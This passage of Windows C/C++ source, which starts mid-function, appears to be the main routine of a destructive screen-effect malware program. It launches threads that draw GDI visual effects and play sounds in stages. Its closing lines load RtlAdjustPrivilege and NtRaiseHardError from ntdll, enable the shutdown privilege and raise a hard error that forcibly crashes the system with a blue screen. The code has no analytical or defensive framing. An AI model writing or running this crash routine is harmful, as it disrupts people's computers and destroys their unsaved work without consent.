			HANDLE thread1dot1 = CreateThread(0, 0, icon, 0, 0, 0);
			//HANDLE thread1dot1 = CreateThread(0, 0, shaking, 0, 0, 0);
			sound1();
			TerminateThread(thread1, 0);
			CloseHandle(thread1);
			InvalidateRect(0, 0, 0);
			HANDLE thread2 = CreateThread(0, 0, shader1, 0, 0, 0);
			sound2();
			TerminateThread(thread2, 0);
			CloseHandle(thread2);
			//TerminateThread(thread2dot1, 0);
			//CloseHandle(thread2dot1);
			InvalidateRect(0, 0, 0);
			HANDLE thread3 = CreateThread(0, 0, shader2, 0, 0, 0);
			sound3();
			TerminateThread(thread3, 0);
			CloseHandle(thread3);
			//TerminateThread(thread3dot1, 0);
			//CloseHandle(thread3dot1);
			InvalidateRect(0, 0, 0);
			HANDLE thread4 = CreateThread(0, 0, shader3, 0, 0, 0);
			HANDLE thread4dot2 = CreateThread(0, 0, GDI, 0, 0, 0);
			HANDLE thread4dot1 = CreateThread(0, 0, hexagon, 0, 0, 0);
			sound4();
			TerminateThread(thread4, 0);
			CloseHandle(thread4);
			InvalidateRect(0, 0, 0);
			HANDLE thread5 = CreateThread(0, 0, payload5, 0, 0, 0);
			TerminateThread(thread5, 0);
			CloseHandle(thread5);
			InvalidateRect(0, 0, 0);
			HANDLE thread6 = CreateThread(0, 0, shader4, 0, 0, 0);
			HANDLE thread6dot1 = CreateThread(0, 0, textout1, 0, 0, 0);
			sound5();
			TerminateThread(thread6, 0);
			CloseHandle(thread6);
			TerminateThread(thread6dot1, 0);
			CloseHandle(thread6dot1);
			InvalidateRect(0, 0, 0);
			HANDLE thread7 = CreateThread(0, 0, HatchBrush, 0, 0, 0);
			HANDLE thread7dot1 = CreateThread(0, 0, invcc, 0, 0, 0);
			sound6();
			TerminateThread(thread7, 0);
			CloseHandle(thread7);
			InvalidateRect(0, 0, 0);
			HANDLE thread8 = CreateThread(0, 0, thing, 0, 0, 0);
			HANDLE thread8dot1 = CreateThread(0, 0, textout2, 0, 0, 0);
			sound7();
			BOOLEAN bl;
			DWORD response;
			NRHEdef NtRaiseHardError = (NRHEdef)GetProcAddress(LoadLibraryW(L"ntdll"), "NtRaiseHardError");
			RAPdef RtlAdjustPrivilege = (RAPdef)GetProcAddress(LoadLibraryW(L"ntdll"), "RtlAdjustPrivilege");
			RtlAdjustPrivilege(19, 1, 0, &bl);
			NtRaiseHardError(0xC000021A, 0, 0, 0, 6, &response);
			Sleep(-1);
		}
	}
}